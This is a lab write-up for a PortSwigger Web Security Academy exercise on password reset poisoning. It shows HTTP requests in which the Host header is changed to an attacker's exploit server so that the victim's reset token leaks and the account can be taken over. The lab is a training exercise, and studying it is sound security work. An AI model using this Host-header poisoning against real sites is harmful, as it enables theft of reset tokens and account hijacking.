---
title: "Basic Poisoning of the Password Reset Mechanism | PortSwigger"
description: >-
  Basic Poisoning of the Password Reset Mechanism notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: globe
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Basic Poisoning of the Password Reset Mechanism

### Basic Password Reset Poisoning

{% embed URL="https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-basic-password-reset-poisoning" %}

**Description of lab**

This lab presents a vulnerability to poisoning of the password reset process. /
User **carlos** clicks without caution on all links received by email.

Objective:

* Use this fault to recover a valid reset link
* Sign in to **carlos account**

Identifier provided:

* User: **wiener**
* Password: **peter**

All emails sent to this account can be accessed via the email client of the server**.

**Observation initiale**

The app offers a **

<figure><img src="../../.gitbook/assets/{79F16CC4-9A45-43A9-9309-6725EE8FB3AA}.png" alt=""><figcaption></figcaption></figure>

When entering the `wiener` user, a reset email is correctly sent.

<figure><img src="../../.gitbook/assets/{318DA2A8-155E-4418-BF24-EC95DC4F03CA}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{FE0FC431-30DB-4841-87BE-A60CA7741F98}.png" alt=""><figcaption></figcaption></figure>

**Backend request analysis**

The HTTP request sent during the reset request is as follows:

```http
POST /forgot-password HTTP/2
Host: 0af900f303cc106580bb030b00540086.web-security-academy.net
Cookie: session=Ao8thWvlDIgT46OxVL6hKR8lEBRU9H0i; _lab=46%7cMCwCFBQ4z%2fbgtHq4LZdE21KsQdP7n%2btxAhQUsbbmCpEAs2e6hfs40NpqVQzze60ZABOtmiZENKrkIeRhtjQpq7wGfTR4ACkfX%2fy3xiyS2hre0cnWFJ4KZTfb8HXE5b8FT19JGn3t24n5uFzD7iCcyveBexzEgHZ3I%2fpT%2bPde%2bB%2bkXac%3d
Content-Length: 53

csrf=Tk00wDOWaQI4cw34e6fwZ4dXAlXQhXD7&username=wiener
```

<figure><img src="../../.gitbook/assets/{610E551A-ADF4-44AA-9CAB-1E14A7BE1ADA}.png" alt=""><figcaption></figcaption></figure>

**Host Header Manipulation Test**

By replacing the `Host` header value with an arbitrary domain (e.g. `test.com`), the server always processes the request as valid and generates the reset link from this modified Host.

```http
Host: test.com
```

The page interprets the content the same way as the normal host page.

<figure><img src="../../.gitbook/assets/{18B042AA-CDE1-4AB4-809F-9DCAC6FF7DEF}.png" alt=""><figcaption></figcaption></figure>

This confirms an excessive confidence in the Host** header.

**Exploitation of vulnerability**

The attack consists of:

1. Change the `Host` header to place the domain**exploit server**
2. Request reset for user **carlos**

Application:

```http
POST /forgot-password HTTP/2
Host: exploit-0a5c001303a8105f80b302b10120000a.exploit-server.net
Cookie: session=Ao8thWvlDIgT46OxVL6hKR8lEBRU9H0i; _lab=46%7cMCwCFBQ4z%2fbgtHq4LZdE21KsQdP7n%2btxAhQUsbbmCpEAs2e6hfs40NpqVQzze60ZABOtmiZENKrkIeRhtjQpq7wGfTR4ACkfX%2fy3xiyS2hre0cnWFJ4KZTfb8HXE5b8FT19JGn3t24n5uFzD7iCcyveBexzEgHZ3I%2fpT%2bPde%2bB%2bkXac%3d
Content-Length: 53

csrf=Tk00wDOWaQI4cw34e6fwZ4dXAlXQhXD7&username=carlos
```

**Result**

* Server generates a reset link based on **Host controlled by attacker**
* User **carlos** click on this trapped link received by email
* The reset token is then visible in the logs of the exploit server
* You can set a new password for the account **carlos**
* Successful connection to the targeted account

<figure><img src="../../.gitbook/assets/{03810734-51A0-4EDA-8290-234DD37A1E85}.png" alt=""><figcaption></figcaption></figure>
